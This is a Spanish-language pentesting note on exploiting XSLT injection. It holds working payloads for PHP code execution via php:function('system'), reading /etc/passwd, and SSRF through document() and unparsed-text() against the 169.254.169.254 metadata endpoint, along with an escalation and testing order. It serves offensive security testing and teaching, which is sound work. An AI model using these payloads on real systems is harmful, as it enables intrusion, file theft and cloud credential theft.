---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - Server-Side/XSLT
Descripción: "El payload de php:function no ejecuta sin su declaración de namespace, document() falla en silencio y registerPHPFunctions() abre todo PHP por defecto"
Fecha de actualización: 2026-12-21
Nota previa: "[[01 - Fingerprinting y capacidades del procesador XSLT]]"
Nota siguiente: "[[03 - Prevención y detección de XSLT]]"
Area: "[[XSLT.base|XSLT]]"
---

Con el procesador [[01 - Fingerprinting y capacidades del procesador XSLT|identificado]], hay tres vectores y están ordenados por impacto: ejecución de código, lectura de ficheros y SSRF.

# RCE en PHP: `php:function`

El vector más contundente, y el que más se escribe mal.

> [!danger]+ El payload que circula por ahí no ejecuta
> Casi todos los *writeups* dan el payload como `<xsl:value-of select="php:function('system','id')" />` a secas. <mark style="background: #FF5582A6;">Así no funciona</mark>: `php:` es un prefijo de espacio de nombres y hay que **declararlo**. El ejemplo de la documentación oficial de PHP lo declara en el elemento raíz de la hoja:
>
> ```xml
> xmlns:php="http://php.net/xsl"
> ```
>
> Si tu inyección está en medio del cuerpo de una plantilla y no puedes tocar la raíz, declara el espacio de nombres **en el propio elemento que inyectas**, que es XML perfectamente válido:
>
> ```xml
> <xsl:value-of xmlns:php="http://php.net/xsl" select="php:function('system','id')" />
> ```
>
> Esta es la diferencia entre "el objetivo no es vulnerable" y una shell. Pruébalo siempre con el espacio de nombres declarado antes de descartar el vector.

## Por qué está habilitado

Porque quien lo activó probablemente no leyó la advertencia. La documentación de PHP, en un recuadro de aviso, dice verbatim:

> *"`functions` defaults to null, meaning that by default calling this method enables access to **all** PHP functions."*
>
> — [PHP, `XSLTProcessor::registerPHPFunctions`](https://www.php.net/manual/en/xsltprocessor.registerphpfunctions.php)

<mark style="background: #8000E1A6;">Un desarrollador que quería usar `ucfirst` dentro de una plantilla llamó a `registerPHPFunctions()` sin argumentos y habilitó `system`, `file_get_contents`, `eval` y todo lo demás.</mark> Ese es el caso real, y es por lo que merece la pena probarlo en cualquier objetivo PHP con XSLT.

La firma completa es `registerPHPFunctions(array|string|null $functions = null): void`, y acepta una cadena con un nombre, un array indexado de nombres o un array asociativo que mapea nombre a *callable*. Disponible desde PHP 5.0.4.

## Escalado

```xml
<!-- 1. Confirmar con algo inocuo -->
<xsl:value-of xmlns:php="http://php.net/xsl" select="php:function('phpversion')" />

<!-- 2. Lectura de ficheros -->
<xsl:value-of xmlns:php="http://php.net/xsl"
              select="php:function('file_get_contents','/etc/passwd')" />

<!-- 3. Ejecución -->
<xsl:value-of xmlns:php="http://php.net/xsl" select="php:function('system','id')" />
```

Si `system` está en `disable_functions`, la lista de alternativas es la misma que en cualquier [[09 - Inyección de código y funciones peligrosas|RCE de PHP]]: `passthru`, `shell_exec`, `exec`, `popen`, `proc_open`.

> [!warning]+ `php:functionString` no está documentado
> Aparece en prácticamente todos los *cheatsheets* como alternativa a `php:function`. <mark style="background: #FFB8EBA6;">Comprobado el 2026-12-21: **no aparece en la documentación oficial de PHP**</mark>, solo en notas de usuario que ella misma califican de no documentada. Pruébalo si `php:function` falla —puede existir— pero no lo des por hecho ni lo cites como mecanismo conocido en un reporte.
>
> Dos límites más que vienen de notas de usuario, no del manual: `php:function('Clase::metodo', …)` requiere un método **estático**, y la sintaxis `->` para métodos de instancia no funciona.

# Lectura de ficheros y SSRF: `document()`

El vector que funciona **sin** funciones de extensión, y por tanto el que aplica cuando el objetivo no es PHP.

La especificación lo describe así:

> *"The document function allows access to XML documents other than the main source document."*
>
> *"This string is treated as a URI reference; the resource identified by the URI is retrieved."*

```xml
<!-- SSRF -->
<xsl:value-of select="document('http://169.254.169.254/latest/meta-data/')" />

<!-- Lectura local, si el esquema file:// está soportado -->
<xsl:value-of select="document('file:///etc/passwd')" />
```

> [!important]+ Por qué el SSRF por XSLT es casi siempre ciego
> Dos razones, y las dos salen de la especificación.
>
> **Primera, el fallo es silencioso.** El W3C dice: *"If there is an error retrieving the resource, then the XSLT processor may signal an error; if it does not signal an error, it must recover by returning an **empty node-set**."* <mark style="background: #FF5582A6;">O sea que un recurso inalcanzable devuelve vacío, no un error</mark> — exactamente igual que un recurso vacío, o que un esquema no soportado. No puedes distinguir "no llegué" de "llegué y no había nada".
>
> **Segunda, el contenido tiene que ser XML.** `document()` **parsea** lo que trae. Un `/etc/passwd` no es XML bien formado, así que aunque la lectura funcione, el resultado suele ser un error de parseo en vez del contenido. Eso convierte el vector en un oráculo: el *error de parseo* confirma que el fichero existe y se leyó, aunque no te enseñe el texto.
>
> Conclusión operativa: para confirmar el SSRF, usa un [[04 - Blind SSRF|canal out-of-band]] —un dominio de Collaborator o tu propio servidor— en vez de esperar ver la respuesta. El DNS lookup es la señal.

Y lo que permite ese `file://` o lo bloquea no es el estándar sino el procesador. En el `libxslt` de PHP son dos preferencias de seguridad **independientes**: la de red (`XSL_SECPREF_READ_NETWORK`) y la de fichero local (`XSL_SECPREF_READ_FILE`). <mark style="background: #FFB86CA6;">Desactivar solo la de ficheros deja el SSRF intacto</mark>, que es el error de endurecimiento típico.

# XSLT 2.0 y 3.0

Si el fingerprint dio 2.0 o superior, se abren vectores que en 1.0 no existen:

```xml
<!-- 2.0: leer un fichero como texto plano, sin parsearlo como XML -->
<xsl:value-of select="unparsed-text('/etc/passwd', 'utf-8')" />

<!-- 2.0: también sirve como SSRF, y devuelve texto -->
<xsl:value-of select="unparsed-text('http://169.254.169.254/latest/meta-data/')" />
```

<mark style="background: #ADCCFFA6;">`unparsed-text()` resuelve justamente el problema de `document()`</mark>: no parsea, así que te devuelve el contenido tal cual. Donde existe, es el vector preferente para lectura y para SSRF con respuesta visible.

En 3.0, `xsl:evaluate` evalúa una expresión XPath construida dinámicamente — es la primitiva que convierte una inyección en un XPath arbitrario, con el alcance que eso dé en ese procesador.

# Escribir ficheros

Existe una extensión `exsl:document` de EXSLT que se cita habitualmente como vía de **escritura** de ficheros, lo que la convertiría en RCE donde se pueda escribir un `.php` o un `.jsp`. <mark style="background: #FFB8EBA6;">No la he verificado</mark>: la página de documentación de EXSLT que la describe devolvía `404` el 2026-12-21, así que no doy aquí ni su URI de espacio de nombres ni su comportamiento exacto. Si te encuentras un procesador con EXSLT habilitado, consúltalo en la documentación del procesador concreto antes de construir el payload.

> [!tip]+ El orden de pruebas, para no perder el tiempo
> 1. **Confirmar la interpretación** con los delimitadores de [[01 - Fingerprinting y capacidades del procesador XSLT|la nota anterior]].
> 2. **`php:function('phpversion')` con su `xmlns:php`** — si es PHP, es una línea y lo resuelve todo.
> 3. **`unparsed-text()`** si la versión es ≥ 2.0.
> 4. **`document()` contra un canal OOB** — confirma SSRF aunque no veas nada.
> 5. **`document('file://…')`** sobre un fichero que **sí** sea XML válido (un `web.config`, un `.xml` de la propia app), para que el resultado sea legible en vez de un error de parseo.
>
> El paso 5 es el que más gente se salta: probar `file:///etc/passwd` primero garantiza un error de parseo y te hace creer que el vector está cerrado.

## Fuentes

- [W3C — XSLT 1.0](https://www.w3.org/TR/xslt-10/): las citas verbatim de `document()` y la recuperación con *empty node-set*
- [PHP — `XSLTProcessor::registerPHPFunctions`](https://www.php.net/manual/en/xsltprocessor.registerphpfunctions.php): la advertencia verbatim sobre el valor por defecto `null`, la firma completa, el espacio de nombres `http://php.net/xsl` del ejemplo oficial, y la ausencia de `php:functionString` en el texto oficial
- Las preferencias de seguridad de `libxslt` y el orden de pruebas son propios. `exsl:document` queda **sin verificar** por 404 de su documentación
- Consultado todo el 2026-12-21
